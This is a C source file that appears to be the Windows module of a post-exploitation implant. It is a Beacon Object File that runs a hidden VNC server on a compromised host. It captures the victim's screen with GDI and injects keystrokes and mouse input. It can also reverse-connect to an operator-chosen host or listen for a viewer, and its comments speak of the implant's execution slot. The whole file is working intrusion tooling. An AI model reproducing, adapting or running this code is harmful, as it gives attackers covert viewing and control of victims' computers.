/* vnc_windows.c — Windows (COFF) backend for the RFB/VNC server BOF.
 *
 * Screen capture via GDI (BitBlt + GetDIBits -> 32bpp BGRX), input injection
 * via SendInput, transport via Winsock2. All Win32 APIs are declared with the
 * loader's  LIB$Func  convention and __declspec(dllimport), so the COFF loader
 * emits __imp_<LIB>$<Func> and resolves them through LoadLibraryA+GetProcAddress.
 *
 * Build (see build.sh): zig cc -target x86_64-windows-gnu -c ...
 */
#include "rfb.h"

typedef unsigned long long SOCKET;
typedef void *HANDLE;
#define INVALID_SOCKET (~(SOCKET)0)
#define SOCKET_ERROR   (-1)

/* ---- Win32 externs (LIB$Func => __imp_LIB$Func via the loader) ----------- */

WINBOF_IMPORT void *__stdcall USER32$GetDC(void *hwnd);
WINBOF_IMPORT int   __stdcall USER32$ReleaseDC(void *hwnd, void *hdc);
WINBOF_IMPORT int   __stdcall USER32$GetSystemMetrics(int index);
WINBOF_IMPORT unsigned int __stdcall USER32$SendInput(unsigned int n, void *inputs, int cb);
WINBOF_IMPORT short __stdcall USER32$VkKeyScanA(char ch);
WINBOF_IMPORT int   __stdcall USER32$SetProcessDPIAware(void);

WINBOF_IMPORT void *__stdcall GDI32$CreateCompatibleDC(void *hdc);
WINBOF_IMPORT void *__stdcall GDI32$CreateCompatibleBitmap(void *hdc, int w, int h);
WINBOF_IMPORT void *__stdcall GDI32$SelectObject(void *hdc, void *obj);
WINBOF_IMPORT int   __stdcall GDI32$BitBlt(void *dst, int x, int y, int w, int h,
                                           void *src, int sx, int sy, unsigned int rop);
WINBOF_IMPORT int   __stdcall GDI32$GetDIBits(void *hdc, void *hbm, unsigned int start,
                                              unsigned int lines, void *bits,
                                              void *bi, unsigned int usage);
WINBOF_IMPORT int   __stdcall GDI32$DeleteObject(void *obj);
WINBOF_IMPORT int   __stdcall GDI32$DeleteDC(void *hdc);

WINBOF_IMPORT int      __stdcall WS2_32$WSAStartup(unsigned short ver, void *data);
WINBOF_IMPORT SOCKET   __stdcall WS2_32$socket(int af, int type, int proto);
WINBOF_IMPORT int      __stdcall WS2_32$connect(SOCKET s, const void *name, int len);
WINBOF_IMPORT int      __stdcall WS2_32$bind(SOCKET s, const void *name, int len);
WINBOF_IMPORT int      __stdcall WS2_32$listen(SOCKET s, int backlog);
WINBOF_IMPORT SOCKET   __stdcall WS2_32$accept(SOCKET s, void *addr, int *addrlen);
WINBOF_IMPORT int      __stdcall WS2_32$recv(SOCKET s, char *buf, int len, int flags);
WINBOF_IMPORT int      __stdcall WS2_32$send(SOCKET s, const char *buf, int len, int flags);
WINBOF_IMPORT int      __stdcall WS2_32$setsockopt(SOCKET s, int lvl, int opt, const char *v, int n);
WINBOF_IMPORT int      __stdcall WS2_32$closesocket(SOCKET s);
WINBOF_IMPORT unsigned short __stdcall WS2_32$htons(unsigned short v);
WINBOF_IMPORT unsigned int   __stdcall WS2_32$inet_addr(const char *cp);

WINBOF_IMPORT HANDLE __stdcall KERNEL32$GetProcessHeap(void);
WINBOF_IMPORT void  *__stdcall KERNEL32$HeapAlloc(HANDLE h, unsigned int flags, unsigned long long sz);
WINBOF_IMPORT int    __stdcall KERNEL32$HeapFree(HANDLE h, unsigned int flags, void *p);

#define AF_INET       2
#define SOCK_STREAM   1
#define SOL_SOCKET    0xffff
#define SO_REUSEADDR  0x0004
/* Winsock's SO_RCVTIMEO takes a DWORD of MILLISECONDS, unlike the POSIX
   struct timeval the ELF twin uses. accept() honours it. */
#define SO_RCVTIMEO   0x1006

/* Default seconds to wait for a viewer in bind mode. Bounded on purpose: this
   BOF holds the implant's single BOF execution slot while it runs, so an
   unbounded accept() means no other BOF can ever run on that host again.
   See pkg/bof/inflight.go. */
#define BIND_WAIT_DEFAULT 120
#define SRCCOPY       0x00CC0020u
#define SM_CXSCREEN   0
#define SM_CYSCREEN   1
#define BI_RGB        0
#define DIB_RGB_COLORS 0

/* SendInput flags */
#define INPUT_MOUSE          0
#define INPUT_KEYBOARD       1
#define MOUSEEVENTF_MOVE     0x0001
#define MOUSEEVENTF_ABSOLUTE 0x8000
#define MOUSEEVENTF_LEFTDOWN 0x0002
#define MOUSEEVENTF_LEFTUP   0x0004
#define MOUSEEVENTF_RIGHTDOWN 0x0008
#define MOUSEEVENTF_RIGHTUP  0x0010
#define MOUSEEVENTF_MIDDLEDOWN 0x0020
#define MOUSEEVENTF_MIDDLEUP 0x0040
#define MOUSEEVENTF_WHEEL    0x0800
#define KEYEVENTF_KEYUP      0x0002

/* Win32 structs, laid out to match x64 ABI exactly. */
typedef struct {
    unsigned int  biSize;
    int           biWidth;
    int           biHeight;
    unsigned short biPlanes;
    unsigned short biBitCount;
    unsigned int  biCompression;
    unsigned int  biSizeImage;
    int           biXPelsPerMeter;
    int           biYPelsPerMeter;
    unsigned int  biClrUsed;
    unsigned int  biClrImportant;
} BITMAPINFOHEADER;

typedef struct {
    BITMAPINFOHEADER bmiHeader;
    unsigned int     bmiColors[1];
} BITMAPINFO;

typedef struct {
    long dx, dy;
    unsigned int mouseData;
    unsigned int dwFlags;
    unsigned int time;
    unsigned long long dwExtraInfo;
} MOUSEINPUT;

typedef struct {
    unsigned short wVk;
    unsigned short wScan;
    unsigned int dwFlags;
    unsigned int time;
    unsigned long long dwExtraInfo;
} KEYBDINPUT;

typedef struct {
    unsigned int type;
    union { MOUSEINPUT mi; KEYBDINPUT ki; } u;
} INPUT;

struct sin {
    unsigned short family;
    unsigned short port;    /* network byte order */
    unsigned int   addr;    /* network byte order */
    unsigned char  zero[8];
};

typedef struct {
    SOCKET sock;
    void  *hdcScreen;
    void  *hdcMem;
    void  *hbm;
    int    w, h;
    int    prev_mask;
} winstate;

/* ---- rfb_ops backend ----------------------------------------------------- */

static int ws_get_size(void *ctx, int *w, int *h) {
    winstate *s = (winstate *)ctx;
    *w = s->w; *h = s->h;
    return (s->w > 0 && s->h > 0) ? 0 : -1;
}

static int ws_capture(void *ctx, unsigned char *bgra, int w, int h) {
    winstate *s = (winstate *)ctx;
    BITMAPINFO bi;
    if (!GDI32$BitBlt(s->hdcMem, 0, 0, w, h, s->hdcScreen, 0, 0, SRCCOPY))
        return -1;
    b_memset(&bi, 0, sizeof(bi));
    bi.bmiHeader.biSize     = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth    = w;
    bi.bmiHeader.biHeight   = -h;   /* negative => top-down rows */
    bi.bmiHeader.biPlanes   = 1;
    bi.bmiHeader.biBitCount = 32;
    bi.bmiHeader.biCompression = BI_RGB;
    /* 32bpp BI_RGB DIB is stored B,G,R,X per pixel — exactly the BGRA the
     * RFB core consumes (alpha byte ignored). */
    if (GDI32$GetDIBits(s->hdcMem, s->hbm, 0, (unsigned int)h, bgra, &bi, DIB_RGB_COLORS) == 0)
        return -1;
    return 0;
}

/* Translate an RFB (X11) keysym to a Windows virtual-key code. */
static unsigned short keysym2vk(unsigned int ks) {
    if (ks >= 0xFFBE && ks <= 0xFFC9) return (unsigned short)(0x70 + (ks - 0xFFBE)); /* F1..F12 */
    switch (ks) {
        case 0xFF08: return 0x08; /* BackSpace */
        case 0xFF09: return 0x09; /* Tab */
        case 0xFF0D: return 0x0D; /* Return */
        case 0xFF1B: return 0x1B; /* Escape */
        case 0xFF50: return 0x24; /* Home */
        case 0xFF51: return 0x25; /* Left */
        case 0xFF52: return 0x26; /* Up */
        case 0xFF53: return 0x27; /* Right */
        case 0xFF54: return 0x28; /* Down */
        case 0xFF55: return 0x21; /* Page_Up */
        case 0xFF56: return 0x22; /* Page_Down */
        case 0xFF57: return 0x23; /* End */
        case 0xFF63: return 0x2D; /* Insert */
        case 0xFFFF: return 0x2E; /* Delete */
        case 0xFFE1: case 0xFFE2: return 0x10; /* Shift */
        case 0xFFE3: case 0xFFE4: return 0x11; /* Control */
        case 0xFFE9: case 0xFFEA: return 0x12; /* Alt */
        case 0xFFEB: return 0x5B; /* Super_L -> LWIN */
        case 0xFFEC: return 0x5C; /* Super_R -> RWIN */
        case 0x0020: return 0x20; /* space */
        default: break;
    }
    if (ks < 0x100) {                       /* Latin-1 printable */
        short v = USER32$VkKeyScanA((char)ks);
        if (v != -1) return (unsigned short)(v & 0xff);
    }
    return 0;
}

static void ws_key(void *ctx, int down, unsigned int keysym) {
    INPUT in;
    unsigned short vk = keysym2vk(keysym);
    (void)ctx;
    if (!vk) return;
    b_memset(&in, 0, sizeof(in));
    in.type = INPUT_KEYBOARD;
    in.u.ki.wVk = vk;
    in.u.ki.dwFlags = down ? 0 : KEYEVENTF_KEYUP;
    USER32$SendInput(1, &in, sizeof(INPUT));
}

static void ws_send_mouse(unsigned int flags, int dx, int dy, int data) {
    INPUT in;
    b_memset(&in, 0, sizeof(in));
    in.type = INPUT_MOUSE;
    in.u.mi.dx = dx;
    in.u.mi.dy = dy;
    in.u.mi.mouseData = (unsigned int)data;
    in.u.mi.dwFlags = flags;
    USER32$SendInput(1, &in, sizeof(INPUT));
}

static void ws_pointer(void *ctx, int mask, int px, int py) {
    winstate *s = (winstate *)ctx;
    int prev = s->prev_mask;
    int nx = (s->w > 1) ? (px * 65535 / (s->w - 1)) : 0;
    int ny = (s->h > 1) ? (py * 65535 / (s->h - 1)) : 0;

    ws_send_mouse(MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE, nx, ny, 0);

    if ((mask & 1) && !(prev & 1)) ws_send_mouse(MOUSEEVENTF_LEFTDOWN, nx, ny, 0);
    if (!(mask & 1) && (prev & 1)) ws_send_mouse(MOUSEEVENTF_LEFTUP, nx, ny, 0);
    if ((mask & 2) && !(prev & 2)) ws_send_mouse(MOUSEEVENTF_MIDDLEDOWN, nx, ny, 0);
    if (!(mask & 2) && (prev & 2)) ws_send_mouse(MOUSEEVENTF_MIDDLEUP, nx, ny, 0);
    if ((mask & 4) && !(prev & 4)) ws_send_mouse(MOUSEEVENTF_RIGHTDOWN, nx, ny, 0);
    if (!(mask & 4) && (prev & 4)) ws_send_mouse(MOUSEEVENTF_RIGHTUP, nx, ny, 0);
    /* wheel: RFB button 4 = up, button 5 = down (edge-triggered) */
    if ((mask & 8)  && !(prev & 8))  ws_send_mouse(MOUSEEVENTF_WHEEL, nx, ny, 120);
    if ((mask & 16) && !(prev & 16)) ws_send_mouse(MOUSEEVENTF_WHEEL, nx, ny, -120);

    s->prev_mask = mask;
}

static int ws_recv(void *ctx, void *buf, int len) {
    return WS2_32$recv(((winstate *)ctx)->sock, (char *)buf, len, 0);
}
static int ws_send(void *ctx, const void *buf, int len) {
    return WS2_32$send(((winstate *)ctx)->sock, (const char *)buf, len, 0);
}
static void *ws_alloc(void *ctx, unsigned long sz) {
    (void)ctx; return KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), 0, (unsigned long long)sz);
}
static void ws_freem(void *ctx, void *p) {
    (void)ctx; if (p) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, p);
}

/* ---- BOF entry ----------------------------------------------------------- */

void go(char *args, int len) {
    datap parser;
    char *mode, *host, *ports, *waits;
    int port, r, waitsec;
    winstate ws;
    rfb_ops ops;
    struct sin sa;
    unsigned char wsadata[512];
    SOCKET fd, connfd = INVALID_SOCKET;

    b_memset(&ws, 0, sizeof(ws));

    BeaconDataParse(&parser, args, len);
    mode  = BeaconDataExtract(&parser, 0);
    host  = BeaconDataExtract(&parser, 0);
    ports = BeaconDataExtract(&parser, 0);
    /* Optional 4th argument: seconds to wait for a viewer in bind mode. Older
       callers pack three, and BeaconDataExtract returns NULL past the end, so
       they keep working and get the default. */
    waits = BeaconDataExtract(&parser, 0);
    port  = b_atoi(ports);
    waitsec = waits ? b_atoi(waits) : 0;
    if (waitsec <= 0 || waitsec > 3600) waitsec = BIND_WAIT_DEFAULT;
    if (!mode) mode = "connect";
    if (!host || !*host) host = "127.0.0.1";
    if (port <= 0 || port > 65535) port = 5500;

    USER32$SetProcessDPIAware();

    /* Set up GDI capture pipeline. */
    ws.w = USER32$GetSystemMetrics(SM_CXSCREEN);
    ws.h = USER32$GetSystemMetrics(SM_CYSCREEN);
    if (ws.w <= 0 || ws.h <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "vncserver: could not read screen metrics");
        return;
    }
    ws.hdcScreen = USER32$GetDC(0);
    if (!ws.hdcScreen) { BeaconPrintf(CALLBACK_ERROR, "vncserver: GetDC failed"); return; }
    ws.hdcMem = GDI32$CreateCompatibleDC(ws.hdcScreen);
    ws.hbm    = GDI32$CreateCompatibleBitmap(ws.hdcScreen, ws.w, ws.h);
    if (!ws.hdcMem || !ws.hbm) {
        BeaconPrintf(CALLBACK_ERROR, "vncserver: GDI setup failed");
        goto cleanup_gdi;
    }
    GDI32$SelectObject(ws.hdcMem, ws.hbm);

    if (WS2_32$WSAStartup(0x0202, wsadata) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "vncserver: WSAStartup failed");
        goto cleanup_gdi;
    }

    fd = WS2_32$socket(AF_INET, SOCK_STREAM, 0);
    if (fd == INVALID_SOCKET) { BeaconPrintf(CALLBACK_ERROR, "vncserver: socket() failed"); goto cleanup_gdi; }

    b_memset(&sa, 0, sizeof(sa));
    sa.family = AF_INET;
    sa.port   = WS2_32$htons((unsigned short)port);

    if (mode[0] == 'b') {           /* bind: listen for a viewer */
        int one = 1;
        int tmo = waitsec * 1000;   /* Winsock wants milliseconds */
        WS2_32$setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, (const char *)&one, sizeof(one));
        sa.addr = WS2_32$inet_addr(host);          /* 0.0.0.0 if "0.0.0.0" */
        if (WS2_32$bind(fd, &sa, sizeof(sa)) != 0 || WS2_32$listen(fd, 1) != 0) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: bind/listen on :%d failed", port);
            WS2_32$closesocket(fd); goto cleanup_gdi;
        }
        WS2_32$setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, (const char *)&tmo, sizeof(tmo));
        BeaconPrintf(CALLBACK_OUTPUT, "vncserver: listening on %s:%d (%dx%d), %ds for a viewer",
                     host, port, ws.w, ws.h, waitsec);
        connfd = WS2_32$accept(fd, 0, 0);
        WS2_32$closesocket(fd);
        if (connfd == INVALID_SOCKET) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: no viewer connected within %ds — "
                         "giving up so other BOFs can run on this host", waitsec);
            goto cleanup_gdi;
        }
    } else {                        /* connect: reverse to vncviewer -listen */
        sa.addr = WS2_32$inet_addr(host);
        if (sa.addr == 0xffffffffu) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: bad IPv4 '%s' (reverse mode needs a dotted quad)", host);
            WS2_32$closesocket(fd); goto cleanup_gdi;
        }
        if (WS2_32$connect(fd, &sa, sizeof(sa)) != 0) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: connect to %s:%d failed", host, port);
            WS2_32$closesocket(fd); goto cleanup_gdi;
        }
        connfd = fd;
        BeaconPrintf(CALLBACK_OUTPUT, "vncserver: reverse-connected to %s:%d (%dx%d)", host, port, ws.w, ws.h);
    }

    if (connfd == INVALID_SOCKET) {
        BeaconPrintf(CALLBACK_ERROR, "vncserver: no client connection");
        goto cleanup_gdi;
    }

    ws.sock      = connfd;
    ops.ctx      = &ws;
    ops.get_size = ws_get_size;
    ops.capture  = ws_capture;
    ops.key      = ws_key;
    ops.pointer  = ws_pointer;
    ops.net_recv = ws_recv;
    ops.net_send = ws_send;
    ops.alloc    = ws_alloc;
    ops.freem    = ws_freem;
    ops.logf     = 0;

    r = rfb_serve(&ops);
    WS2_32$closesocket(connfd);
    if (r >= 0)
        BeaconPrintf(CALLBACK_OUTPUT, "vncserver: session ended, %d frames served", r);
    else
        BeaconPrintf(CALLBACK_ERROR, "vncserver: session error %d", r);

cleanup_gdi:
    if (ws.hbm)       GDI32$DeleteObject(ws.hbm);
    if (ws.hdcMem)    GDI32$DeleteDC(ws.hdcMem);
    if (ws.hdcScreen) USER32$ReleaseDC(0, ws.hdcScreen);
}
